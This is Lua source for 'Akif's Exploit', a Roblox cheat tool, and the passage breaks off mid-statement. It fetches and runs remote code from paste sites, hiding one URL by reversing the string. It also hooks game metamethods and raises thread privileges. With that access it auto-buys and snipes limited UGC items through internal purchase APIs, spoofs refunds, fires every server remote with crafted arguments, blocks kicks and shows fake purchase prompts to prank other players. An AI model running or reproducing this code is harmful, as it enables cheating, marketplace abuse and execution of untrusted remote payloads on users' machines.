
local v388, v389 = pcall(function()
    getgenv().akif_version = '0.0.1'

    local u1 = tick()
    local v2 = {
        ['Change Log'] = false,
        Home = false,
        ['UGC Limiteds'] = false,
        Remotes = false,
        Games = false,
        Players = false,
        Network = false,
        ['Input Automations'] = false,
        ['Purchase Exploits'] = true,
    }

    if getgenv().akifConfig == nil then
        getgenv().akifConfig = v2
    end

    getgenv().akifLoaded = false

    local v3, v4, v5 = pairs(v2)

    while true do
        local v6 = v3(v4, v5)

        if v6 == nil then
            break
        end

        v5 = v6

        if getgenv().akifConfig[v6] == nil then
            getgenv().akifConfig[v6] = v2[v6]
        end
    end

    local u7 = queue_on_teleport or queueonteleport
    local u8 = toclipboard or (setrbxclipboard or setclipboard)
    local u9 = clonefunc or clonefunction
    local u10 = set_thread_identity or (setthreadcaps or setthreadidentity)

    if not fire_touch_interests then
        local _ = firetouchinterests
    end
    if getnamecallmethod and not get_namecall_method then
        local _ = getnamecallmethod
    end

    local _Part = Instance.new('Part')
    local v12, v13, v14 = pairs(getreg())

    while true do
        local v15

        v14, v15 = v12(v13, v14)

        if v14 == nil then
            local v21 = {
                invalidate = function(p16)
                    if InstanceList then
                        local v17, v18, v19 = pairs(InstanceList)

                        while true do
                            local v20

                            v19, v20 = v17(v18, v19)

                            if v19 == nil then
                                break
                            end
                            if v20 == p16 then
                                InstanceList[v19] = nil

                                return p16
                            end
                        end
                    end
                end,
            }

            if not cloneref then
                getgenv().cloneref = v21.invalidate
            end

            getrenv().Visit = cloneref(game:GetService('Visit'))
            getrenv().MarketplaceService = cloneref(game:GetService('MarketplaceService'))
            getrenv().HttpRbxApiService = cloneref(game:GetService('HttpRbxApiService'))

            local v22 = cloneref(game:GetService('CoreGui'))

            cloneref(game:GetService('ContentProvider'))
            cloneref(game:GetService('RunService'))
            cloneref(game:GetService('Stats'))

            local u23 = cloneref(game:GetService('Players'))
            local u24 = cloneref(game:GetService('NetworkClient'))
            local u25 = cloneref(game:GetService('VirtualUser'))
            local u26 = cloneref(game:GetService('ProximityPromptService'))
            local u27 = cloneref(game:GetService('Lighting'))
            local u28 = cloneref(game:GetService('AssetService'))
            local u29 = cloneref(game:GetService('TeleportService'))
            local _Network = settings().Network

            UserSettings():GetService('UserGameSettings')

            getrenv().getgenv = u9(getgenv)

            local _Message = Instance.new('Message')

            _Message.Text = 'Made By Akif'
            _Message.Name = '\u{c3}\u{b0}\u{c5}\u{b8}\u{e2}\u{20ac}\u{2122}\u{e2}\u{20ac}\u{b9}\u{c3}\u{a2}\u{c2}\u{9d}\u{e2}\u{201a}\u{ac}  \u{c3}\u{b0}\u{c2}\u{9d}\u{e2}\u{20ac}\u{153}\u{c2}\u{9d}\u{c3}\u{b0}\u{c2}\u{9d}\u{e2}\u{20ac}\u{153}\u{cb}\u{153}\u{c3}\u{b0}\u{c2}\u{9d}\u{e2}\u{20ac}\u{153}\u{e2}\u{20ac}\u{201c}\u{c3}\u{b0}\u{c2}\u{9d}\u{e2}\u{20ac}\u{153}\u{e2}\u{20ac}\u{201c}\u{c3}\u{b0}\u{c2}\u{9d}\u{e2}\u{20ac}\u{153}\u{c2}\u{90}\u{c3}\u{a2}\u{e2}\u{201a}\u{ac}\u{e2}\u{201a}\u{ac}! \u{c3}\u{b0}\u{c2}\u{9d}\u{e2}\u{20ac}\u{153}\u{e2}\u{20ac}\u{201d}\u{c3}\u{b0}\u{c2}\u{9d}\u{e2}\u{20ac}\u{153}\u{c2}\u{90}\u{c3}\u{b0}\u{c2}\u{9d}\u{e2}\u{20ac}\u{153}\u{e2}\u{20ac}\u{2122}\u{c3}\u{b0}\u{c2}\u{9d}\u{e2}\u{20ac}\u{153}\u{c5}\u{a1}  \u{c3}\u{a2}\u{c2}\u{9d}\u{e2}\u{201a}\u{ac}\u{c3}\u{b0}\u{c5}\u{b8}\u{e2}\u{20ac}\u{2122}\u{e2}\u{20ac}\u{b9}'
            _Message.Parent = v22

            task.wait(0.1)

            getgenv().stealth_call = function(p32)
                getrenv()._set = u9(u10)

                local u33 = nil

                u33 = hookmetamethod(game, '__index', function(p34, p35)
                    task.spawn(function()
                        _set(7)
                        task.wait(0.1)

                        local v36, v37 = pcall(function()
                            loadstring(p32)()
                        end)

                        print(v36, v37)

                        if v36 then
                            Instance.new('LocalScript').Parent = Visit
                        end
                    end)
                    hookmetamethod(game, '__index', u33)

                    return u33(p34, p35)
                end)
            end

            local function u40(p38)
                local _Part2 = p38:FindFirstAncestorWhichIsA('Part')

                if _Part2 then
                    if firetouchinterest then
                        task.spawn(function()
                            firetouchinterest(_Part2, u23.LocalPlayer.Character:FindFirstChild('HumanoidRootPart'), 1)
                            wait()
                            firetouchinterest(_Part2, u23.LocalPlayer.Character:FindFirstChild('HumanoidRootPart'), 0)
                        end)
                    end

                    _Part2.CFrame = u23.LocalPlayer.Character:FindFirstChild('HumanoidRootPart').CFrame
                end
            end

            local v41, v42, v43 = pairs(game.RobloxReplicatedStorage:GetDescendants())
            local u44 = u23

            while true do
                local u45

                v43, u45 = v41(v42, v43)

                if v43 == nil then
                    break
                end

                pcall(function()
                    u45:Destroy()
                end)
            end

            task.spawn(function()
                local u46 = loadstring(game:HttpGet('https://discord-kitten.fun/p/raw/tf61mc8d21'))()
                local _AkifsExploit = u46:Window("Akif's Exploit " .. getgenv().akif_version .. ' - THE BEST!'):Server("Akif's Exploit", 'http://www.roblox.com/asset/?id=6031075938')

                if getgenv().akifConfig['Change Log'] then
                    local _ChangeLog = _AkifsExploit:Channel('Change Log')

                    _ChangeLog:Label('Thanks for using us!')
                    _ChangeLog:Label('--------------')
                    _ChangeLog:Button("Roll for Akif's UGC", function()
                        loadstring(game:HttpGet('https://i.e-z.host/p/raw/dzuro8ini7'))()
                    end)
                    _ChangeLog:Label('Readded Gambling for UGCS! (Flex UGC CODES)')
                    _ChangeLog:Label('--------------')
                    _ChangeLog:Label('1.5.2/3')
                    _ChangeLog:Label('ADDED AUTOSEARCHER')
                    _ChangeLog:Label('Added Loop Remote fire')
                    _ChangeLog:Label('You can choose what channels you can use!')
                end
                if getgenv().akifConfig.Home then
                    local _Home = _AkifsExploit:Channel('Home')
                    local v50 = _Home

                    _Home.Label(v50, "\nThank you for using Akif's Exploit!\nThe #2 UGC Games Penetration Testing Tool! (mine is still better)")

                    local v51 = _Home

                    _Home.Label(v51, 'Check out the other Discord channels to see our available tools!')

                    local v52 = _Home

                    _Home.Label(v52, "The most up-to-date Akif's Exploit")

                    local v53 = _Home

                    _Home.Seperator(v53)

                    local v54 = _Home

                    _Home.Toggle(v54, 'Anti Kick (Client)', false, function(p55)
                        if p55 == 'true' then
                            local u56 = nil

                            u56 = hookmetamethod(game, '__namecall', function(p57, ...)
                                local v58 = {...}

                                if getnamecallmethod() ~= 'Kick' then
                                    return u56(p57, unpack(v58))
                                end
                                if v58[1] then
                                    u46:Notification('Kick Attempt', 'There was an attempt to kick player from client.', 'Okay.')
                                end

                                return nil
                            end)
                        end
                    end)

                    local v59 = _Home

                    _Home.Seperator(v59)

                    local v60 = _Home

                    _Home.Button(v60, 'Credits', function()
                        u46:Notification('Credits', 'created by chel, maintained by redblue', 'Okay!')
                    end)
                    task.spawn(function()
                        repeat
                            task.wait()
                        until getgenv().akifLoaded == true

                        _Home:Label("                            Akif's Exploit loaded in " .. string.format('%s seconds.', string.format('%.2f', tostring(tick() - u1))))
                    end)
                end
                if getgenv().akifConfig['UGC Limiteds'] then
                    local _UGCLimiteds = _AkifsExploit:Channel('UGC Limiteds')

                    _UGCLimiteds:Label('Looking for Remote Bruteforcing? Check out #Remotes!')
                    _UGCLimiteds:Seperator()
                    _UGCLimiteds:Label('\nThis will auto purchase any limited that gets prompted!\nThis is recommended to use in the rolimons game.\n')
                    _UGCLimiteds:Label('With this, you can get #1 serials of web UGC item drops!')
                    _UGCLimiteds:Button('Teleport to Rolimons UGC Game', function()
                        u29:Teleport(14056754882, u44.LocalPlayer)
                    end)

                    getgenv().AutoClickerPurchase = false

                    _UGCLimiteds:Toggle('Enable Auto Click Purchaser', false, function(p62)
                        getgenv().AutoClickerPurchase = p62

                        while getgenv().AutoClickerPurchase and task.wait() do
                            task.spawn(function()
                                if game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator:FindFirstChild('Prompt') and (game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator.Prompt:FindFirstChild('AlertContents') and (game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator.Prompt.AlertContents:FindFirstChild('Footer') and (game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator.Prompt.AlertContents.Footer:FindFirstChild('Buttons') and (game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator.Prompt.AlertContents.Footer.Buttons:FindFirstChild('2') and (game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator.Prompt.AlertContents.Footer.Buttons[2]:FindFirstChild('ButtonContent').ButtonMiddleContent and game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator.Prompt.AlertContents.Footer.Buttons[2]:FindFirstChild('ButtonContent').ButtonMiddleContent:FindFirstChildOfClass('TextLabel')))))) then
                                    local _AbsolutePosition = game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator.Prompt.AlertContents.Footer.Buttons[2].AbsolutePosition

                                    game:GetService('VirtualInputManager'):SendMouseButtonEvent(_AbsolutePosition.X + tonumber(55), _AbsolutePosition.Y + tonumber(65.5), 0, true, game, 1)
                                    task.wait()
                                    game:GetService('VirtualInputManager'):SendMouseButtonEvent(_AbsolutePosition.X + tonumber(55), _AbsolutePosition.Y + tonumber(65.5), 0, false, game, 1)
                                end
                            end)
                        end
                    end)

                    getgenv().AutoClickerError = false

                    _UGCLimiteds:Toggle('Enable Auto Click Error Button', false, function(p64)
                        getgenv().AutoClickerError = p64

                        while getgenv().AutoClickerError and task.wait() do
                            task.spawn(function()
                                if game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator:FindFirstChild('Prompt') and (game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator.Prompt:FindFirstChild('AlertContents') and (game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator.Prompt.AlertContents:FindFirstChild('Footer') and (game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator.Prompt.AlertContents.Footer:FindFirstChild('Buttons') and (not game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator.Prompt.AlertContents.Footer.Buttons:FindFirstChild('2') and game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator.Prompt.AlertContents.Footer.Buttons:FindFirstChild('1'))))) then
                                    local _AbsolutePosition2 = game.CoreGui.PurchasePrompt.ProductPurchaseContainer.Animator.Prompt.AlertContents.Footer.Buttons[1].AbsolutePosition

                                    game:GetService('VirtualInputManager'):SendMouseButtonEvent(_AbsolutePosition2.X + tonumber(55), _AbsolutePosition2.Y + tonumber(65.5), 0, true, game, 1)
                                    task.wait()
                                    game:GetService('VirtualInputManager'):SendMouseButtonEvent(_AbsolutePosition2.X + tonumber(55), _AbsolutePosition2.Y + tonumber(65.5), 0, false, game, 1)
                                end
                            end)
                        end
                    end)
                    _UGCLimiteds.Seperator()

                    getgenv().openConsole = false

                    _UGCLimiteds:Toggle('Open console after purchase?', getgenv().openConsole, function(p66)
                        getgenv().openConsole = p66
                    end)

                    getgenv().BuyPaidItems = false

                    _UGCLimiteds:Toggle('Auto Purchase Paid Items (For Below)', false, function(p67)
                        getgenv().BuyPaidItems = p67
                    end)

                    local u68 = loadstring(game:HttpGet(string.reverse('debme//:sptth') .. string.reverse('zo553xy4hv/war/p/liaf.')))()

                    _UGCLimiteds:Toggle('Auto Purchaser', false, function(p69)
                        if p69 then
                            u46:Notification('Waiting', 'Waiting for any free UGC item to be prompted...', 'Okay!')

                            getrenv()._set = u9(u10)

                            local u70 = nil

                            u70 = hookmetamethod(game, '__index', function(p71, p72)
                                task.spawn(function()
                                    _set(7)
                                    task.wait()

                                    getgenv().promptpurchaserequestedv2 = MarketplaceService.PromptPurchaseRequestedV2:Connect(function(...)
                                        u46:Notification('Prompt Detected', 'If this is a UGC item, this script will attempt purchase. Please check console.', 'Okay!')

                                        local v73 = tick()

                                        t = {...}

                                        local v74 = t[2]
                                        local v75 = t[5]
                                        local v76 = t[6]
                                        local v77 = MarketplaceService:GetProductInfo(v74)
                                        local _ProductId = v77.ProductId
                                        local v79 = getgenv().BuyPaidItems ~= true and 0 or v77.PriceInRobux
                                        local _CollectibleItemId = v77.CollectibleItemId
                                        local _CollectibleProductId = v77.CollectibleProductId

                                        print('Double checking if we got the right info...')
                                        print('PurchaseAuthToken: ' .. v76)
                                        print('IdempotencyKey: ' .. v75)
                                        print('CollectibleItemId: ' .. _CollectibleItemId)
                                        print('CollectibleProductId: ' .. _CollectibleProductId)
                                        print('ProductId (SHOULD BE 0): ' .. _ProductId)
                                        print('Price: ' .. v79)
                                        print('-------------------------------------------------------')
                                        warn('FIRST PURCHASE ATTEMPT')

                                        local v82, v83, v84 = pairs(MarketplaceService:PerformPurchase(Enum.InfoType.Asset, _ProductId, v79, tostring(game:GetService('HttpService'):GenerateGUID(false)), true, _CollectibleItemId, _CollectibleProductId, v75, tostring(v76)))

                                        while true do
                                            local v85

                                            v84, v85 = v82(v83, v84)

                                            if v84 == nil then
                                                break
                                            end

                                            print(v84, v85)
                                        end

                                        local v86 = tick() - v73

                                        print('Bought Item! Took ' .. tostring(v86) .. ' seconds')

                                        if getgenv().openConsole == true then
                                            u68.press(Enum.KeyCode.F9)
                                        end
                                    end)
                                end)
                                hookmetamethod(game, '__index', u70)

                                return u70(p71, p72)
                            end)
                        else
                            getgenv().promptpurchaserequestedv2:Disconnect()
                            u46:Notification('Stopped', 'Stopped waiting for any free UGC item to be prompted...', 'Okay!')
                        end
                    end)
                    _UGCLimiteds:Toggle('Auto Purchaser V2 (WEB ONLY)', false, function(p87)
                        if p87 then
                            u46:Notification('Waiting', 'Waiting for any free UGC item to be prompted...', 'Okay!')

                            getrenv()._set = u9(u10)

                            local u88 = nil

                            u88 = hookmetamethod(game, '__index', function(p89, p90)
                                task.spawn(function()
                                    _set(7)
                                    task.wait()

                                    getgenv().promptpurchaserequestedv2 = MarketplaceService.PromptPurchaseRequestedV2:Connect(function(...)
                                        u46:Notification('Prompt Detected', 'If this is a UGC item, this script will attempt purchase. Please check console.', 'Okay!')

                                        local u91 = tick()

                                        t = {...}

                                        local v92 = t[2]
                                        local u93 = MarketplaceService:GetProductInfo(v92)

                                        pcall(function()
                                            tick()

                                            local v94 = getgenv().BuyPaidItems ~= true and 0 or u93.PriceInRobux
                                            local v95 = '{"collectibleItemId":"' .. tostring(u93.CollectibleItemId) .. '","collectibleProductId":"' .. tostring(u93.CollectibleProductId) .. '","expectedCurrency":1,"expectedPrice":' .. tostring(v94) .. ',"idempotencyKey":"' .. tostring(game:GetService('HttpService'):GenerateGUID(false)) .. '","expectedSellerId":' .. tostring(u93.Creator.Id) .. ',"expectedSellerType":"' .. tostring(u93.Creator.CreatorType) .. '","expectedPurchaserType":"User","expectedPurchaserId":' .. tostring(game.Players.LocalPlayer.UserId) .. '}'

                                            print(v95)
                                            _post('https://apis.roblox.com/marketplace-sales/v1/item/' .. tostring(u93.CollectibleItemId) .. '/purchase-item', v95)
                                            wait()

                                            local v96 = tick() - u91

                                            print('Bought Item! Took ' .. tostring(v96) .. ' seconds')
                                        end)
                                    end)
                                end)
                                hookmetamethod(game, '__index', u88)

                                return u88(p89, p90)
                            end)
                        else
                            getgenv().promptpurchaserequestedv2:Disconnect()
                            u46:Notification('Stopped', 'Stopped waiting for any free UGC item to be prompted...', 'Okay!')
                        end
                    end)
                    _UGCLimiteds:Toggle('Auto Purchaser (Bulk Purchaser)', false, function(p97)
                        if p97 then
                            u46:Notification('Waiting', 'Waiting for any free UGC item to be prompted...', 'Okay!')

                            getrenv()._set = u9(u10)

                            local u98 = nil

                            u98 = hookmetamethod(game, '__index', function(p99, p100)
                                task.spawn(function()
                                    _set(7)
                                    task.wait()

                                    getgenv().promptbulkpurchaserequestedv2 = MarketplaceService.PromptBulkPurchaseRequested:Connect(function(...)
                                        u46:Notification('Bulk Prompt Detected', 'If this is a UGC item, this script will attempt purchase. Please check console.', 'Okay!')

                                        local v101 = tick()

                                        t = {...}

                                        local v102 = t[3] or {}
                                        local v103 = t[6] or {}

                                        print('Double checking if we got the right info...')
                                        print('orderRequest: ' .. tostring(v102))
                                        print('options: ' .. tostring(v103))
                                        print('-------------------------------------------------------')
                                        warn('FIRST PURCHASE ATTEMPT')

                                        local v104, v105, v106 = pairs(MarketplaceService:PerformBulkPurchase(v102, v103))

                                        while true do
                                            local v107

                                            v106, v107 = v104(v105, v106)

                                            if v106 == nil then
                                                break
                                            end

                                            print(v106, v107)
                                        end

                                        local v108 = tick() - v101

                                        print('Bought Item(s)! Took ' .. tostring(v108) .. ' seconds')

                                        if getgenv().openConsole == true then
                                            u68.press(Enum.KeyCode.F9)
                                        end
                                    end)
                                end)
                                hookmetamethod(game, '__index', u98)

                                return u98(p99, p100)
                            end)
                        else
                            getgenv().promptbulkpurchaserequestedv2:Disconnect()
                            u46:Notification('Stopped', 'Stopped waiting for any free UGC item to be prompted...', 'Okay!')
                        end
                    end)
                    _UGCLimiteds:Seperator()
                    _UGCLimiteds:Toggle('Auto Refund (games with refund system)', false, function(p109)
                        if p109 then
                            getrenv()._set = u9(u10)

                            local u110 = nil

                            u110 = hookmetamethod(game, '__index', function(p111, p112)
                                task.spawn(function()
                                    _set(7)
                                    task.wait()

                                    getgenv().promptpurchaserequestedv2Refund = MarketplaceService.PromptPurchaseRequestedV2:Connect(function(...)
                                        u46:Notification('Prompt Detected', 'If this is a UGC item, this script will attempt to refund.', 'Okay!')

                                        redblueee = {...}

                                        local v113 = redblueee[2]

                                        game:GetService('MarketplaceService'):SignalPromptPurchaseFinished(game.Players.LocalPlayer, tonumber(v113), false)
                                        task.wait(0.25)
                                        game:GetService('MarketplaceService'):SignalPromptPurchaseFinished(game.Players.LocalPlayer, tostring(v113), false)
                                    end)
                                end)
                                hookmetamethod(game, '__index', u110)

                                return u110(p111, p112)
                            end)
                        else
                            getgenv().promptpurchaserequestedv2Refund:Disconnect()
                            u46:Notification('Stopped', 'Stopped waiting for any free UGC item to be prompted...', 'Okay!')
                        end
                    end)
                    _UGCLimiteds:Label('\nFake Prompts! (Requested by @atellie)\nPrank people that you got an item!\n')
                    _UGCLimiteds:Label('This prompts a UGC item but buying it will error.')
                    _UGCLimiteds:Textbox('Enter the Id of the item you wanna prompt!', 'Enter a UGC Item Id...', true, function(p114)
                        local u115 = tonumber(p114)

                        if type(u115) ~= 'number' then
                            u46:Notification('Error', 'You must enter an Item ID.', 'Okay!')
                        else
                            local v116 = MarketplaceService:GetProductInfo(u115)
                            local _ = v116.CollectibleProductId
                            local _ = v116.CollectibleItemId
                            local _ = v116.PriceInRobux

                            getrenv()._set = u9(u10)

                            local u117 = nil

                            u117 = hookmetamethod(game, '__index', function(p118, p119)
                                task.spawn(function()
                                    _set(7)
                                    task.wait()
                                    MarketplaceService:PromptPurchase(u44.LocalPlayer, u115)
                                end)
                                hookmetamethod(game, '__index', u117)

                                return u117(p118, p119)
                            end)

                            task.wait(0.2)
                            pcall(function()
                                Visit:FindFirstChild('LocalScript'):Destroy()
                            end)
                        end
                    end)

                    getrenv()._set = u9(u10)

                    local function u127(p120, p121)
                        local v125, v126 = pcall(function()
                            local u122 = nil
                            local _ = hookmetamethod(game, '__index', function(p123, p124)
                                task.spawn(function()
                                    _set(7)
                                    task.wait()
                                    game:GetService('HttpRbxApiService'):PostAsyncFullUrl(p120, p121)
                                end)
                                hookmetamethod(game, '__index', u122)

                                return u122(p123, p124)
                            end)
                        end)

                        if not v125 or v126 then
                            warn(v126)
                        end
                    end

                    _UGCLimiteds:Seperator()
                    _UGCLimiteds:Label("\nUwU Sniper, Created by Redblue, this is like the good ol' days\ni miss xolo and mewt\nno prompt needed and basically instant \n")

                    local u128 = 123456789

                    _UGCLimiteds:Textbox('Enter the Id of the item you Want Snipe!', 'Enter a UGC Item Id...', false, function(p129)
                        u128 = tonumber(p129)
                    end)

                    local u130 = 0.15

                    _UGCLimiteds:Textbox('Enter the Speed of the Sniper!', 'Enter a Speed...', false, function(p131)
                        u130 = tonumber(p131)
                    end)

                    local u132 = 1
                    local u133 = 0

                    _UGCLimiteds:Textbox('Enter the Buy Limit!', 'Enter a Limit...', false, function(p134)
                        u132 = tonumber(p134)
                    end)

                    local u135 = false

                    _UGCLimiteds:Toggle('Check if its free', u135, function(p136)
                        u135 = p136
                    end)

                    local u137 = nil
                    local u138 = nil
                    local u139 = 0
                    local u140 = false

                    _UGCLimiteds:Toggle('Enable UwU Sniper (No Prompt Needed)', false, function(p141)
                        u133 = 0
                        u137 = p141
                        u140 = false

                        if u137 == true then
                            u139 = 0
                            u138 = game:GetService('MarketplaceService'):GetProductInfo(u128)

                            local v142 = ''

                            if type(u138) == 'table' then
                                local v143, v144, v145 = pairs(u138)

                                while true do
                                    local v146

                                    v145, v146 = v143(v144, v145)

                                    if v145 == nil then
                                        break
                                    end
                                    if type(v146) ~= 'table' then
                                        v142 = v142 .. tostring(v145) .. ': ' .. tostring(v146) .. '\n'
                                    end
                                    if type(v146) == 'table' then
                                        local v147, v148, v149 = pairs(v146)

                                        while true do
                                            local v150

                                            v149, v150 = v147(v148, v149)

                                            if v149 == nil then
                                                break
                                            end

                                            v142 = v142 .. tostring(v149) .. ': ' .. tostring(v150) .. '\n'
                                        end
                                    end
                                end
                            end

                            u46:Notification("Akif's Exploit Sniper Started!", 'Information Grabbed:\n' .. tostring(v142), 'Close!')
                        end

                        while u137 == true and not u140 do
                            u138 = game:GetService('MarketplaceService'):GetProductInfo(u128)

                            pcall(function()
                                u139 = u139 + 1

                                print('Sniping! Checks: ' .. tostring(u139))

                                if u138.IsForSale == true then
                                    local v151 = tick()
                                    local v152 = '{"collectibleItemId":"' .. tostring(u138.CollectibleItemId) .. '","collectibleProductId":"' .. tostring(u138.CollectibleProductId) .. '","expectedCurrency":1,"expectedPrice":' .. tostring(u138.PriceInRobux) .. ',"idempotencyKey":"' .. tostring(game:GetService('HttpService'):GenerateGUID(false)) .. '","expectedSellerId":' .. tostring(u138.Creator.Id) .. ',"expectedSellerType":"' .. tostring(u138.Creator.CreatorType) .. '","expectedPurchaserType":"User","expectedPurchaserId":' .. tostring(game.Players.LocalPlayer.UserId) .. '}'

                                    print(v152)

                                    if u135 ~= true then
                                        u127('https://apis.roblox.com/marketplace-sales/v1/item/' .. tostring(u138.CollectibleItemId) .. '/purchase-item', v152)

                                        u133 = u133 + 1
                                    elseif u138.PriceInRobux == 0 then
                                        u127('https://apis.roblox.com/marketplace-sales/v1/item/' .. tostring(u138.CollectibleItemId) .. '/purchase-item', v152)

                                        u133 = u133 + 1
                                    end

                                    wait()

                                    local v153 = tick() - v151

                                    print('Bought Item! Took ' .. tostring(v153) .. ' seconds')
                                    task.wait(1)
                                end
                            end)

                            if u132 <= u133 then
                                u140 = true
                            end

                            task.wait(u130)
                        end
                    end)
                    _UGCLimiteds:Seperator()

                    getgenv().AutoSearchakif = false

                    _UGCLimiteds:Toggle('Enable Free Web Auto Search', false, function(p154)
                        getgenv().AutoSearchakif = p154

                        pcall(function()
                            local _httpspastefyappPq7EfNmHraw = game:HttpGet('https://pastefy.app/Pq7EfNmH/raw')
                            local v156 = game:GetService('HttpService'):JSONDecode(_httpspastefyappPq7EfNmHraw)

                            if v156.Web and v156.Web.id then
                                latestfreeugcid = tonumber(v156.Web.id)
                            end
                        end)

                        while getgenv().AutoSearchakif and task.wait(0.5) do
                            task.spawn(function()
                                pcall(function()
                                    local _httpspastefyappPq7EfNmHraw2 = game:HttpGet('https://pastefy.app/Pq7EfNmH/raw')
                                    local v158 = game:GetService('HttpService'):JSONDecode(_httpspastefyappPq7EfNmHraw2)

                                    if v158.Web and (v158.Web.id and latestfreeugcid ~= tonumber(v158.Web.id)) then
                                        latestfreeugcid = tonumber(v158.Web.id)
                                        u138 = game:GetService('MarketplaceService'):GetProductInfo(latestfreeugcid)

                                        local v159 = '{"collectibleItemId":"' .. tostring(u138.CollectibleItemId) .. '","collectibleProductId":"' .. tostring(u138.CollectibleProductId) .. '","expectedCurrency":1,"expectedPrice":0,"idempotencyKey":"' .. game:GetService('HttpService'):GenerateGUID(false) .. '","expectedSellerId":' .. tostring(u138.Creator.Id) .. ',"expectedSellerType":"' .. tostring(u138.Creator.CreatorType) .. '","expectedPurchaserType":"User","expectedPurchaserId":' .. tostring(game.Players.LocalPlayer.UserId) .. '}'

                                        print(v159)
                                        u127('https://apis.roblox.com/marketplace-sales/v1/item/' .. tostring(u138.CollectibleItemId) .. '/purchase-item', v159)
                                        u46:Notification('Found Web UGC', 'Found a Web Free UGC with the id: ' .. tostring(latestfreeugcid) .. '. Attempting purchasing', 'Okay!')
                                    end
                                end)
                            end)
                        end
                    end)
                end
                if getgenv().akifConfig.Remotes then
                    local _Remotes = _AkifsExploit:Channel('Remotes')

                    _Remotes:Label('\nFires all remotes in the game as an attempt to prompt the item.\nWarning: This can be risky and can fire a decoy remote!\n')
                    _Remotes:Textbox('UGC Limited Item ID', 'Enter Item ID that you wanna be included in the arguments...', false, function(p161)
                        local v162 = tonumber(p161)

                        if type(v162) ~= 'number' then
                            u46:Notification('Error', "That's... not an Item ID.", 'Okay!')
                        else
                            getgenv().limitedidforfiringremotewithakif = v162

                            u46:Notification('Success', 'The script now remembers that the Item ID you want is ' .. tostring(v162) .. '!', 'Okay!')
                        end
                    end)
                    _Remotes:Toggle('string = true | number = false (UGC ID)', false, function(p163)
                        if p163 == true then
                            if getgenv().limitedidforfiringremotewithakif then
                                getgenv().limitedidforfiringremotewithakif = tostring(getgenv().limitedidforfiringremotewithakif)
                            end
                        elseif p163 == false and getgenv().limitedidforfiringremotewithakif then
                            getgenv().limitedidforfiringremotewithakif = tonumber(getgenv().limitedidforfiringremotewithakif)
                        end
                    end)

                    local function u171(p164, p165)
                        local v166, v167, v168 = pairs(game:GetDescendants())
                        local v169 = 0

                        while true do
                            local u170

                            v168, u170 = v166(v167, v168)

                            if v168 == nil then
                                break
                            end
                            if u170:IsA('RemoteEvent') or u170:IsA('UnreliableRemoteEvent') then
                                v169 = v169 + 1

                                task.spawn(function()
                                    u170:FireServer(p164)
                                end)
                            elseif u170:IsA('RemoteFunction') then
                                v169 = v169 + 1

                                task.spawn(function()
                                    u170:InvokeServer(p164)
                                end)
                            end
                        end

                        if p165 == true then
                            u46:Notification('Success', 'Fired ' .. v169 .. ' RemoteEvents and RemoteFunctions', 'Okay!')
                        end
                    end
                    local function u180(p172, p173, p174)
                        local v175, v176, v177 = pairs(game:GetDescendants())
                        local v178 = 0

                        while true do
                            local u179

                            v177, u179 = v175(v176, v177)

                            if v177 == nil then
                                break
                            end
                            if u179:IsA('RemoteEvent') or u179:IsA('UnreliableRemoteEvent') then
                                v178 = v178 + 1

                                task.spawn(function()
                                    u179:FireServer(p172, p173)
                                end)
                                pcall(function()
                                    u179:FireServer(p172, p173)
                                end)
                            elseif u179:IsA('RemoteFunction') then
                                v178 = v178 + 1

                                task.spawn(function()
                                    u179:InvokeServer(p172, p173)
                                end)
                            end
                        end

                        if p174 == true then
                            u46:Notification('Success', 'Fired ' .. v178 .. ' RemoteEvents and RemoteFunctions', 'Okay!')
                        end
                    end
                    local function u188(p181, p182)
                        local v183, v184, v185 = pairs(game:GetDescendants())
                        local v186 = 0

                        while true do
                            local u187

                            v185, u187 = v183(v184, v185)

                            if v185 == nil then
                                break
                            end
                            if u187:IsA('RemoteEvent') or u187:IsA('UnreliableRemoteEvent') then
                                v186 = v186 + 1

                                task.spawn(function()
                                    u187:FireServer(unpack(p181))
                                end)
                            elseif u187:IsA('RemoteFunction') then
                                v186 = v186 + 1

                                task.spawn(function()
                                    u187:InvokeServer(unpack(p181))
                                end)
                            end
                        end

                        if p182 == true then
                            u46:Notification('Success', 'Fired ' .. v186 .. ' RemoteEvents and RemoteFunctions', 'Okay!')
                        end
                    end

                    getgenv().RemoteFireMethod = 'No Arguments/Blank'

                    _Remotes:Dropdown('Remote Arguments...', {
                        'No Arguments/Blank',
                        'Bulk Purchase Function 1',
                        'LocalPlayer',
                        'Your Username',
                        'UGC Item ID',
                        'UGC Item ID, LocalPlayer',
                        'LocalPlayer, UGC Item ID',
                        "'UGC' as a string",
                        "UGC Item ID, 'true' boolean",
                        "'true' boolean",
                        'literal lua code to prompt item',
                        'loadstring prompt item',
                    }, function(p189)
                        getgenv().RemoteFireMethod = p189
                    end)
                    _Remotes:Button('Fire All Remotes', function()
                        if getgenv().limitedidforfiringremotewithakif then
                            local _limitedidforfiringremotewithakif = getgenv().limitedidforfiringremotewithakif

                            if getgenv().RemoteFireMethod ~= 'No Arguments/Blank' then
                                if getgenv().RemoteFireMethod ~= 'Bulk Purchase Function 1' then
                                    if getgenv().RemoteFireMethod ~= 'Bulk Purchase Function 2' then
                                        if getgenv().RemoteFireMethod ~= 'LocalPlayer' then
                                            if getgenv().RemoteFireMethod ~= 'Your Username' then
                                                if getgenv().RemoteFireMethod ~= 'UGC Item ID' then
                                                    if getgenv().RemoteFireMethod ~= 'UGC Item ID, LocalPlayer' then
                                                        if getgenv().RemoteFireMethod ~= 'LocalPlayer, UGC Item ID' then
                                                            if getgenv().RemoteFireMethod ~= "'UGC' as a string" then
                                                                if getgenv().RemoteFireMethod ~= "UGC Item ID, 'true' boolean" then
                                                                    if getgenv().RemoteFireMethod ~= "'true' boolean" then
                                                                        if getgenv().RemoteFireMethod ~= 'literal lua code to prompt item' then
                                                                            if getgenv().RemoteFireMethod == 'loadstring prompt item' then
